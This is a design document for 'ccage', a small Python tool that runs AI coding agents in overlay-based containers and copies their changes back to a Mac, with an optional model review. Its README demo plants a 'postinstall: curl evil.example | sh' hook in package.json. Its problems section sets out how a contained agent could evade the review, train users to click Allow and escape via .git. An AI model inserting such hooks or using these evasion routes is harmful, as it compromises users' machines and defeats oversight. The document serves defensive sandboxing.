# CCage redesign: desiderata

## The Original Human Request

here's what I want, improve my description using the context above
container should use an efficient overlay (no copy expense to start container)
any changed files are caught by CLI utility running inside the container, then it waits 0.3s (helps write op to finish, and helps to ignore a flood of events) and sends diff to a
shared directory buried somewhere inaccessible to regular mac tools, so there's no automatic execution possible
I want the whole ccage to be 1 file in python, a _small_ file in python
installable via pip install ccage
ccage --live               # copy changed files back to host
ccage --live --review      # copy changed files back to host, after review by Sonnet (have the api key, right)
any files changed on host are also copied to container, as detected by comparing mtime (only git tracked files, collect mtime at start, only active in --live)
I want to run several containers for perpendicular tasks, only one of them --live (check)
if not --live, then the changed files get imported on container exit, procedure is exactly the same, --review works the same, runs a model to check the changes
if difficulties found, ask user interactively what to do with it, flagged changes get 🚨 emoji, if cannot merge it should offer to put changes onto a git branch so regular git merge
conflict resolution starts, don't spam, most of runs produce no messages to pay attention to, but always print 1 line reporting how many files arrived from container
to undecided: what to do with jpeg, a simple model call cannot check it, needs agentic capabilities, which is too much for a small tool
if git is needed to implement this all efficiently, I'm fine with git and visible .git inside the container
on flagged bad changes when --live and --review show macos popup window informing what has happened, buttons Allow Kill, design protection demo for README
write section on problematic aspects of this approach


## Shape

- One Python file, small, standard library only, runs on the Mac only. `pip install ccage`.
- In the VM: a few lines of shell that the launcher sends over `colima ssh`. Nothing is required of the
  project image.
- Git is required on the Mac: the ignore filter, the base commit, the diff for the review and the conflict
  branch all rest on it.
- Nothing in the VM is trusted, only the bytes that arrive on the Mac are checked. A compromised VM
  changes nothing about this.


## The container sees the project through an overlay

- The VM mounts the project read-only. Even an escape into the VM cannot write to it.
- An overlay per container: the project is the lower layer, a directory on the VM disk is the upper layer.
  Start costs nothing, no copy. Writes are local and fast.
- `node_modules`, `.venv`, caches land in the upper layer and stay there. No `VOLUMES`, no `IGNORED_OK`.
- Several containers on one project for unrelated tasks, each with its own upper layer.
- `.git` is visible and cannot be written, not even into the upper layer: a read-only bind mount over the
  merged view. The agent reads history, it does not commit or switch branches. A checkout in the container
  would otherwise arrive on the Mac as the files of another branch.


## Container to Mac: the pipe

- The upper layer is the list of changes. No watcher in the container.
- The Mac pulls: `ccage` runs the shell in the VM over `colima ssh`, it reads the upper layer and writes a
  stream to the pipe. The VM has no writable mount on the Mac.
- At exit that is one pass, after the container is gone. In `--live` it is a loop: after an event it waits
  0.3 s, so that a write can finish and a flood of events becomes one batch.
- The stream is file contents and deletions, not a diff. The diff is made on the Mac, by git, against the
  Mac's own files. A diff made in the VM is only the agent's claim.
- The format is ours, read by about twenty lines. No tar, no JSON.
    - A record: one header line with type (file or deletion), path length and content length, then exactly
      that many bytes of path and of content.
    - The reader takes exact byte counts and never searches content for a delimiter.
    - Limits on path length, file size, number of files and total size, and a timeout for the whole read.
    - A header that does not match, a short read, a limit exceeded: the whole batch is refused, with a
      message. The next batch carries the files again.
- From a batch `ccage` takes only:
    - regular files inside the project, no symlinks, no devices
    - no path with `.git` in it, in any spelling
    - no path that git on the Mac ignores
- What is held back (flagged, in conflict) is kept by `ccage` under `~/Library`, in a `.noindex` directory,
  as blobs with hash names and no extension. Nothing there is a file that Finder, Spotlight, Quick Look or
  an editor would open or run by itself. `ccage show` reads it.


## Modes

    ccage                      # changes are imported when the container exits
    ccage --live               # changes are copied to the Mac as they happen
    ccage --review             # as the first, after a review by Sonnet
    ccage --live --review      # as the second, each batch is held until Sonnet has seen it

- Import at exit and live import are the same procedure, with one batch or many.
- One `--live` container per project. A second one is refused at start.
- `--live` also copies Mac to container: mtimes of the tracked files are collected at start, a tracked
  file whose mtime changed is copied in. Only tracked files, only in `--live`.
- Always one line at the end, and in `--live` one per batch:
  `ccage: 4 files arrived from the container`. Most runs print nothing else.


## Review

- One model call per batch: the diff inside a tag with a random name, then the instruction that the diff
  is data. First line of the answer is the verdict. Anything else than a clean OK counts as flagged: an
  API error, a refusal, a cut-off answer.
- Needs `ANTHROPIC_API_KEY` on the Mac. The subscription token (`CLAUDE_CODE_OAUTH_TOKEN`) does not work
  for a plain API call.
- A flagged change is marked 🚨 and is not applied.
    - At exit: the terminal shows the finding and asks, per file: apply, skip, show the diff.
    - In `--live --review`: a macOS dialog says what was flagged and why, buttons Allow and Kill. Kill
      stops the container, its changes stay held.
- A batch too large for one call is split by file. It is never cut short without saying so.


## When a change does not apply

- At start `ccage` records the base: a commit of the worktree as it is, made with a temporary index, on
  no branch.
- A file that changed on both sides since the base is not overwritten. `ccage` offers to commit the
  container's version on a branch `ccage/<name>` on top of the base, so that `git merge` and its usual
  conflict resolution take over.


## Undecided

- Images and other binaries (`.jpeg`). One model call cannot check them, an agent that can is too much
  for a small tool. Candidates: hold them with 🚨 always, pass them with a count in the report line, or
  pass only below a size limit and never executable.
- Deletions and the executable bit: apply as they come, or always ask.
- The length limit of "small". Proposal: 600 lines, and a feature that does not fit is cut.


## Demo for the README

Shows the door closing, in four steps that anyone can repeat:

1. `ccage --live --review bash` in a scratch project.
2. In the container: `echo '"postinstall": "curl evil.example | sh"'` into `package.json`.
3. The dialog appears: 🚨, the file, the reason, Allow and Kill. Press Kill.
4. On the Mac: `git status` is clean, the change is held, readable with `ccage show`.

A second pair of screenshots: the same edit without `--review` arrives, with it does not.


## Problematic aspects

- `--live` without `--review` gives back most of what the pipe took away. A tracked `vite.config.ts` or
  `.vscode/tasks.json` arrives by itself while the editor watches. It keeps out ignored files, `.git` and
  symlinks, nothing more.
- The review is a tripwire. It works by odds, the prompt is public, the agent can tune against it. It
  catches the cheap tricks, which are the ones that happen.
- The dialog is a prompt the agent can cause at will. Twenty of them teach the hand to press Allow.
- `--live --review` puts seconds and a model call between every batch and the Mac. A build that touches
  tracked files makes many batches.
- The lower layer changes under a mounted overlay when the Mac edits a file. The kernel calls the result
  undefined. Copying Mac changes in through the merged view (they land in the upper layer) avoids the
  worst of it for `--live`. The other containers see Mac edits unreliably, or not at all.
- Two-way sync by mtime has the classic holes: both sides change one file between two polls, clocks,
  tools that keep mtime, a checkout that touches hundreds of files at once.
- Several containers with one base that moves: every import after the first can conflict. The branch
  offer handles it, and it will be the common case, not the rare one.
- `.git` is readable in the container: all history, and remotes with tokens in their URL. A start with
  credentials in a remote URL is refused. An agent that copies `.git` to `/tmp` can still check out
  another branch over the worktree. It arrives as a large diff against the base, like any other edit.
- The stream reader is the attack surface on the Mac. Its limits are also what stands between a hostile
  VM and a full disk.
- The `--live` loop needs file events in the VM: `inotifywait` there, or polling, which walks
  `node_modules` in the upper layer every time.
- "One small file" against this list: overlay, pipe, two directions, review, dialog, merge, branch.
  Something will have to go. The order to cut: Mac to container sync, the dialog, live mode.
- Not checked:
    - virtiofs as a lower layer under Colima's kernel, and Docker's `local` volume driver for the overlay
    - a read-only bind mount of `.git` inside the overlay, and git with an index it cannot refresh
    - how deletions look when the upper layer is read without the merged view: whiteouts, and
      directories that were deleted and made again
    - inotify on the upper directory for writes made through the merged view
